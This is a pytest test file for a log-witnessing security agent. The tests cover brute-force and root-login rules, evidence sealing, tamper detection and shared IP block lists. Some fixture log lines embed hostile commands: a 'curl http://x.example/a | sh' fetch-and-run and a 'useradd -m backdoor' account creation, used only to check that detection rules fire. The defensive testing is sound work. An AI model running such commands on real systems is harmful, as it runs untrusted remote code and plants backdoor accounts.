import json
import os
import threading
import time

import pytest

import rules
import witness_agent
from backend_client import Refused, Unreachable
from threats import Warnings, action_of, pattern
from witness_agent import Agent, Outbox, State, WatchedFile

IP = "185.220.101.7"
NORMAL = "Dec 13 09:10:00 srv01 sshd[700]: Accepted publickey for deploy from 10.0.0.14 port 50000 ssh2"
LOGIN = f"Dec 13 09:14:05 srv01 sshd[812]: Accepted password for root from {IP} port 51122 ssh2"
USERADD = "Dec 13 09:14:09 srv01 sudo:     root : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd -m backdoor"


def failed(second: int, ip: str = IP) -> str:
    return f"Dec 13 09:{second // 60:02}:{second % 60:02} srv01 sshd[812]: Failed password for root from {ip} port 51000 ssh2"


# --- Rules ------------------------------------------------------------------


def fired(lines: list[str]) -> list[str]:
    active = rules.all_rules()
    return [rule.id for line in lines for rule in active if rule.check(line, "srv01")]


def test_brute_force_needs_five_failures_in_a_minute():
    assert fired([failed(s) for s in range(4)]) == []
    assert fired([failed(s) for s in range(6)]) == ["brute-force"]
    assert fired([failed(s * 20) for s in range(6)]) == []
    assert fired([failed(s, f"10.0.0.{s}") for s in range(6)]) == []


@pytest.mark.parametrize("line, expected", [
    (LOGIN, ["root-login"]),
    (NORMAL, []),
    (USERADD, ["priv-change"]),
    ("Dec 13 09:14:09 srv01 sudo:   mira : PWD=/home/mira ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx", []),
    ("Dec 13 09:14:09 srv01 sudo: root : COMMAND=/bin/sh -c curl http://x.example/a | sh", ["priv-change"]),
])
def test_single_line_rules(line, expected):
    assert fired([line]) == expected


# --- The agent against a fake backend ---------------------------------------


class FakeBackend:
    url = "fake"

    def __init__(self):
        self.up = True
        self.seals, self.reports, self.drifts, self.checkpoints = [], [], [], []
        self.gone: set[str] = set()
        self.last = {"seq": None, "at": None, "files": []}
        self.warnings, self.sightings = [], []

    def _check(self, incident_id):
        if not self.up:
            raise Unreachable("down")
        if incident_id in self.gone:
            raise Refused(404, "incident_not_found", "gone")

    def seal(self, meta, files):
        self._check(meta["incidentId"])
        incident_id = meta["incidentId"] or f"INC-{len(self.gone) + 1}"
        self.seals.append((incident_id, meta, dict(files)))
        return {"incidentId": incident_id, "version": len(self.seals), "anchored": True, "msFromDetection": 5}

    def heartbeat(self, report):
        self._check(report["incidentId"])
        self.reports.append({file["source"].split("/")[-1]: file["appendOnly"] for file in report["files"]})

    def drift(self, meta, name, content):
        self.drifts.append((name, content))

    def checkpoint(self, body, timeout=None):
        self._check(None)
        self.checkpoints.append(body)
        return {"hostId": "northpeak.srv01", "seq": len(self.checkpoints), "at": "", "tarId": None}

    def last_checkpoint(self, org_id, hostname):
        self._check(None)
        return self.last

    def threats(self, org_id):
        self._check(None)
        return list(self.warnings)

    def sighting(self, body):
        self._check(None)
        new = all(seen["stixId"] != body["stixId"] for seen in self.sightings)
        self.sightings.append(body)
        return {"stixId": body["stixId"], "new": new}


class Server:
    """The agent, its two log files and everything it keeps on disk."""

    def __init__(self, folder, fixed=False):
        self.folder = folder
        self.fixed = fixed
        self.backend = FakeBackend()
        self.write("auth.log", NORMAL)
        self.write("syslog", "Dec 13 09:10:00 srv01 systemd[1]: Started.")
        if fixed:
            self.write("sshd_config", "Port 22", "PermitRootLogin no")
        self.start()

    def start(self):
        names = ("auth.log", "syslog")
        files = [WatchedFile(name, self.folder / name, f"srv01:/var/log/{name}") for name in names]
        if self.fixed:
            files.append(WatchedFile("sshd_config", self.folder / "sshd_config", "srv01:/etc/ssh/sshd_config", "file"))
        self.state = State(self.folder / "state.json", files)
        self.outbox = Outbox(self.folder / "outbox")
        self.pid_file = self.folder / "state.srv01.pid"
        self.agent = Agent("srv01", self.state, self.outbox, self.backend, 0.01, pid_file=self.pid_file)

    def write(self, name, *lines, mode="wb"):
        with (self.folder / name).open(mode) as log:
            log.write("".join(line + "\n" for line in lines).encode())

    def append(self, *lines, name="auth.log"):
        self.write(name, *lines, mode="ab")
        self.agent._look()


def make_server(tmp_path, monkeypatch, fixed=False):
    monkeypatch.setattr(witness_agent, "MIN_SEAL_INTERVAL_S", 0)
    monkeypatch.setattr(witness_agent, "HEARTBEAT_S", 0)
    monkeypatch.setattr(witness_agent, "RETRY_S", 0.01)
    server = Server(tmp_path, fixed)
    server.agent._look()
    return server


@pytest.fixture
def server(tmp_path, monkeypatch):
    return make_server(tmp_path, monkeypatch)


@pytest.fixture
def guarded(tmp_path, monkeypatch):
    """A server that also watches its SSH configuration."""
    return make_server(tmp_path, monkeypatch, fixed=True)


def test_first_seal_takes_every_file_and_later_ones_only_what_changed(server):
    server.append(LOGIN)
    server.agent._send_seals()
    server.append(USERADD)
    server.agent._send_seals()
    (first, meta, files), (second, _, more) = server.backend.seals
    assert first == second and meta["rule"] == "root-login" and meta["line"] == LOGIN
    assert set(files) == {"auth.log", "syslog"} and set(more) == {"auth.log"}
    assert more["auth.log"].startswith(files["auth.log"])


def test_growth_is_fine_and_deleted_lines_are_reported_once(server):
    server.append(LOGIN)
    server.agent._send_seals()
    server.append(NORMAL)
    server.agent._report()
    assert server.backend.reports[-1] == {"auth.log": True, "syslog": True}
    server.write("auth.log", NORMAL)
    server.agent._look()
    server.agent._report()
    server.agent._report()
    assert server.backend.reports[-1] == {"auth.log": False, "syslog": True}
    assert server.backend.drifts == [("auth.log", (NORMAL + "\n").encode())]


def test_a_deleted_log_counts_as_tampering(server):
    server.append(LOGIN)
    server.agent._send_seals()
    (server.folder / "auth.log").unlink()
    server.agent._look()
    server.agent._report()
    assert server.backend.reports[-1]["auth.log"] is False


def test_a_new_seal_does_not_hide_earlier_tampering(server):
    server.append(LOGIN)
    server.agent._send_seals()
    server.write("auth.log", NORMAL)
    server.agent._look()
    server.append(USERADD)
    server.agent._send_seals()
    server.agent._report()
    assert server.backend.reports[-1]["auth.log"] is False


def test_evidence_survives_an_outage_a_cleanup_and_a_restart(server):
    server.backend.up = False
    server.append(LOGIN)
    assert not server.agent._send(server.outbox.take())
    server.write("auth.log", NORMAL)  # the attacker cleans up while the backend is down
    server.start()
    server.agent._look()
    assert len(server.outbox) == 1
    server.backend.up = True
    server.agent._send_seals()
    assert LOGIN.encode() in server.backend.seals[0][2]["auth.log"]
    server.agent._report()
    assert server.backend.reports[-1]["auth.log"] is False
    assert not any((server.folder / "outbox").iterdir())


def test_waiting_seals_are_merged_unless_evidence_would_be_lost(server):
    server.append(LOGIN)
    server.append(USERADD)
    assert len(server.outbox) == 1
    trigger, files = server.outbox.take().trigger, server.outbox.take().files
    assert trigger["rule"] == "root-login" and USERADD.encode() in files["auth.log"]
    server.outbox._sending = None
    server.write("auth.log", NORMAL)
    server.agent._look()
    server.append(USERADD)
    assert len(server.outbox) == 2


def test_starts_a_new_incident_when_the_old_one_is_gone(server):
    server.append(LOGIN)
    server.agent._send_seals()
    server.backend.gone.add("INC-1")
    server.append(USERADD)
    server.agent._send_seals()
    assert [seal[0] for seal in server.backend.seals] == ["INC-1", "INC-2"]
    assert set(server.backend.seals[1][2]) == {"auth.log", "syslog"}


def test_a_demo_reset_makes_the_agent_start_fresh(server):
    server.append(LOGIN)
    server.agent._send_seals()
    server.backend.gone.add("INC-1")
    server.write("auth.log", NORMAL)
    server.agent._look()
    server.agent._report()
    assert server.state.incident_id is None and server.backend.drifts == []
    server.append(LOGIN)
    server.agent._send_seals()
    assert server.backend.seals[-1][0] == "INC-2"


def test_detection_does_not_wait_for_a_slow_backend(server, monkeypatch):
    release = threading.Event()
    answer = server.backend.seal
    monkeypatch.setattr(server.backend, "seal", lambda meta, files: release.wait(5) and answer(meta, files))
    server.append(LOGIN)
    sender = threading.Thread(target=server.agent._send_seals)
    sender.start()
    time.sleep(0.1)
    server.append(USERADD)  # must come back although the first seal still hangs
    assert len(server.outbox) == 2
    release.set()
    sender.join(5)
    server.agent._send_seals()
    assert len(server.backend.seals) == 2


# --- The recorder -----------------------------------------------------------


def intact(body):
    return {file["source"].split("/")[-1]: file["intact"] for file in body["files"]}


def test_checkpoints_start_without_an_attack_and_report_a_rewrite_once(server, capsys):
    agent = server.agent
    agent._restore()
    agent._checkpoint()
    server.append(NORMAL)
    agent._checkpoint()
    server.write("auth.log", NORMAL)  # the attacker removes a line before any rule fired
    agent._checkpoint()
    agent._checkpoint()
    assert [intact(body)["auth.log"] for body in server.backend.checkpoints] == [True, True, False, True]
    assert all(intact(body)["syslog"] for body in server.backend.checkpoints)
    out = capsys.readouterr().out
    assert out.count("REWRITTEN: auth.log") == 1 and "(1 line removed)" in out
    first = server.backend.checkpoints[0]
    assert first["orgId"] == "northpeak" and first["hostname"] == "srv01" and first["intervalSeconds"] == 3
    assert first["incidentId"] is None and "stopping" not in first


def test_a_restarted_agent_finds_what_was_done_while_it_was_dead(server, capsys):
    server.agent._restore()
    server.agent._checkpoint()
    server.backend.last = {"seq": 1, "at": witness_agent.utc_now(), "files": server.backend.checkpoints[-1]["files"]}
    server.write("auth.log", "nothing to see")  # the agent is dead meanwhile
    server.start()
    server.agent._restore()
    server.agent._checkpoint()
    assert intact(server.backend.checkpoints[-1]) == {"auth.log": False, "syslog": True}
    assert "While I was away (0 s), auth.log was rewritten" in capsys.readouterr().out


def test_after_a_restart_with_only_growth_nothing_is_flagged(server, capsys):
    server.agent._restore()
    server.agent._checkpoint()
    server.backend.last = {"seq": 1, "at": witness_agent.utc_now(), "files": server.backend.checkpoints[-1]["files"]}
    server.write("auth.log", NORMAL, NORMAL)
    server.start()
    server.agent._restore()
    server.agent._checkpoint()
    assert all(intact(server.backend.checkpoints[-1]).values())
    assert "the files only grew" in capsys.readouterr().out


def test_no_checkpoints_before_the_backend_said_what_it_last_recorded(server):
    server.backend.up = False
    server.agent._checkpoint_s = 0  # no waiting in a test
    server.agent._record()
    assert not server.agent._restored and server.backend.checkpoints == []


def test_checkpoints_that_could_not_be_sent_are_not_collected(server):
    server.agent._restore()
    server.backend.up = False
    assert not server.agent._checkpoint()
    assert not server.agent._checkpoint()
    server.backend.up = True
    assert server.agent._checkpoint()
    assert len(server.backend.checkpoints) == 1


def test_a_seal_names_the_checkpoint_confirmed_before_its_copy(server):
    server.agent._restore()
    server.agent._checkpoint()
    server.agent._checkpoint()
    server.append(LOGIN)  # copied after checkpoint 2
    server.agent._checkpoint()  # 3 came later and does not fit the copy
    server.start()  # the number survives a restart in the outbox
    server.agent._send_seals()
    meta = server.backend.seals[0][1]
    assert meta["checkpointSeq"] == 2 and meta["orgId"] == "northpeak"


def test_a_seal_before_any_checkpoint_names_none(server):
    server.append(LOGIN)
    server.agent._send_seals()
    assert server.backend.seals[0][1]["checkpointSeq"] is None


def test_checkpoints_name_the_incident_being_sealed_into(server):
    server.agent._restore()
    server.append(LOGIN)
    server.agent._send_seals()
    server.agent._checkpoint()
    assert server.backend.checkpoints[-1]["incidentId"] == "INC-1"


def test_a_planned_stop_is_announced_and_the_pid_file_goes(server):
    server.agent._restore()
    server.agent._write_pid()
    saved = json.loads(server.pid_file.read_text())
    assert saved["pid"] == os.getpid() and saved["hostname"] == "srv01"
    server.agent.stop()
    assert server.backend.checkpoints[-1]["stopping"] is True
    assert not server.pid_file.exists()


def test_a_demo_reset_on_the_backend_is_not_called_tampering(server, capsys):
    server.agent._restore()
    server.agent._checkpoint()
    server.agent._checkpoint()
    server.write("auth.log", NORMAL + " (new baseline)")
    server.backend.checkpoints.clear()  # the backend forgot this server
    server.agent._checkpoint()
    out = capsys.readouterr().out
    assert "REWRITTEN" not in out and "Recording starts over" in out


# --- Files that must not change --------------------------------------------


def test_a_changed_configuration_is_detected_and_sealed(guarded):
    guarded.write("sshd_config", "Port 22", "PermitRootLogin yes")
    guarded.agent._look()
    guarded.agent._send_seals()
    _, meta, files = guarded.backend.seals[0]
    assert meta["rule"] == "config-change"
    assert meta["line"] == "srv01:/etc/ssh/sshd_config now says: PermitRootLogin yes"
    assert files["sshd_config"].endswith(b"PermitRootLogin yes\n")
    assert set(files) == {"auth.log", "syslog", "sshd_config"}
    guarded.agent._report()
    assert guarded.backend.reports[-1]["sshd_config"] is True  # the new state is the sealed one


def test_putting_the_configuration_back_is_not_an_attack(guarded):
    guarded.write("sshd_config", "Port 22", "PermitRootLogin yes")
    guarded.agent._look()
    guarded.agent._send_seals()
    guarded.write("sshd_config", "Port 22", "PermitRootLogin no")
    guarded.agent._look()
    assert len(guarded.outbox) == 0


def test_a_configuration_changed_while_the_agent_was_dead_is_detected_at_start(guarded):
    guarded.agent._look()
    guarded.write("sshd_config", "Port 2222", "PermitRootLogin no")
    guarded.start()
    guarded.agent._look()
    assert len(guarded.outbox) == 1


def test_the_recorder_checks_whole_files_not_just_their_start(guarded):
    guarded.agent._restore()
    guarded.agent._checkpoint()
    guarded.write("sshd_config", "Port 22", "PermitRootLogin no", "PermitEmptyPasswords yes")  # only grew
    guarded.agent._checkpoint()
    body = guarded.backend.checkpoints[-1]
    assert intact(body)["sshd_config"] is False
    assert {file["source"].split("/")[-1]: file["kind"] for file in body["files"]}["sshd_config"] == "file"


# --- Warnings from the other organisations ---------------------------------

WARNED_IP = {"stixId": "indicator--1", "kind": "ip", "value": IP, "name": "x", "sharedBy": "northpeak",
             "sharedAt": "", "tarId": "urn:tar:eip155.31337:0xd788"}
WARNED_USER = {**WARNED_IP, "stixId": "indicator--2", "kind": "user", "value": "backdoor"}
BLOCKED = f"Dec 13 09:20:01 clinic01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC={IP} DST=10.1.0.5 PROTO=TCP DPT=22"


@pytest.mark.parametrize("value, line, found", [
    ("10.0.0.5", "Accepted password for x from 10.0.0.5 port 1", True),
    ("10.0.0.5", "Accepted password for x from 10.0.0.50 port 1", False),
    ("10.0.0.5", "Accepted password for x from 110.0.0.5 port 1", False),
    ("10.0.0.5", "Connection closed by 10.0.0.5.", True),
    ("10.0.0.5", "SRC=10.0.0.5 DST=10.1.0.5", True),
    ("backdoor", "new user: name=backdoor, UID=1004", True),
    ("backdoor", "new user: name=backdoor2, UID=1005", False),
    ("backdoor", "new user: name=xbackdoor, UID=1005", False),
])
def test_only_whole_values_count(value, line, found):
    assert bool(pattern(value).search(line)) is found


def test_a_firewall_line_counts_as_blocked():
    assert action_of(BLOCKED) == "blocked"
    assert action_of(LOGIN) == "seen"


@pytest.fixture
def clinic(tmp_path, monkeypatch):
    server = make_server(tmp_path, monkeypatch)
    monkeypatch.setattr(witness_agent, "THREATS_S", 0)
    server.blocklist = tmp_path / "etc" / "witness-blocklist"
    server.warnings = Warnings(tmp_path / "threats.json", server.blocklist, "clinic01")
    server.agent._warnings = server.warnings
    return server


def blocked(server):
    return [line.split()[0] for line in server.blocklist.read_text().splitlines() if not line.startswith("#")]


def test_a_warning_puts_addresses_on_the_block_list_and_a_withdrawal_takes_them_off(clinic, capsys):
    clinic.backend.warnings = [WARNED_IP, WARNED_USER]
    clinic.agent._listen()
    assert blocked(clinic) == [IP]  # a user name is watched for, but it is not an address
    out = capsys.readouterr().out
    assert f"WARNING from NorthPeak IT: {IP}. Registered as urn:tar:…d788" in out
    assert f"Looked back through auth.log and syslog: {IP} was never here" in out
    clinic.backend.warnings = [WARNED_USER]
    clinic.agent._listen()
    assert blocked(clinic) == []
    assert f"The warning about {IP} was withdrawn" in capsys.readouterr().out


def test_looking_back_finds_the_attacker_and_reports_it_once(clinic, capsys):
    clinic.append(LOGIN)  # before anybody warned
    clinic.backend.warnings = [WARNED_IP]
    clinic.agent._listen()
    clinic.agent._listen()
    [sighting] = clinic.backend.sightings
    assert sighting["stixId"] == "indicator--1" and sighting["action"] == "seen" and sighting["line"] == LOGIN
    assert sighting["orgId"] == "northpeak" and sighting["hostname"] == "srv01"
    assert "LOOKED BACK" in capsys.readouterr().out


def test_an_attacker_who_bounces_off_is_reported_as_blocked_once(clinic):
    clinic.backend.warnings = [WARNED_IP]
    clinic.agent._listen()
    clinic.append(BLOCKED, name="syslog")
    clinic.append(BLOCKED, name="syslog")
    clinic.agent._listen()
    assert [(s["action"], s["line"]) for s in clinic.backend.sightings] == [("blocked", BLOCKED)]


def test_without_the_network_the_list_on_disk_still_protects(clinic):
    clinic.backend.warnings = [WARNED_IP]
    clinic.agent._listen()
    clinic.backend.up = False
    clinic.agent._listen()
    assert blocked(clinic) == [IP]
    again = Warnings(clinic.folder / "threats.json", clinic.blocklist, "clinic01")  # after a restart
    assert list(again.items) == ["indicator--1"]
    clinic.append(BLOCKED, name="syslog")
    clinic.agent._listen()
    assert clinic.backend.sightings == []  # kept until the backend is back
    clinic.backend.up = True
    clinic.agent._listen()
    assert [s["action"] for s in clinic.backend.sightings] == ["blocked"]


def test_a_deleted_block_list_is_written_again(clinic):
    clinic.backend.warnings = [WARNED_IP]
    clinic.agent._listen()
    clinic.blocklist.unlink()
    clinic.agent._listen()
    assert blocked(clinic) == [IP]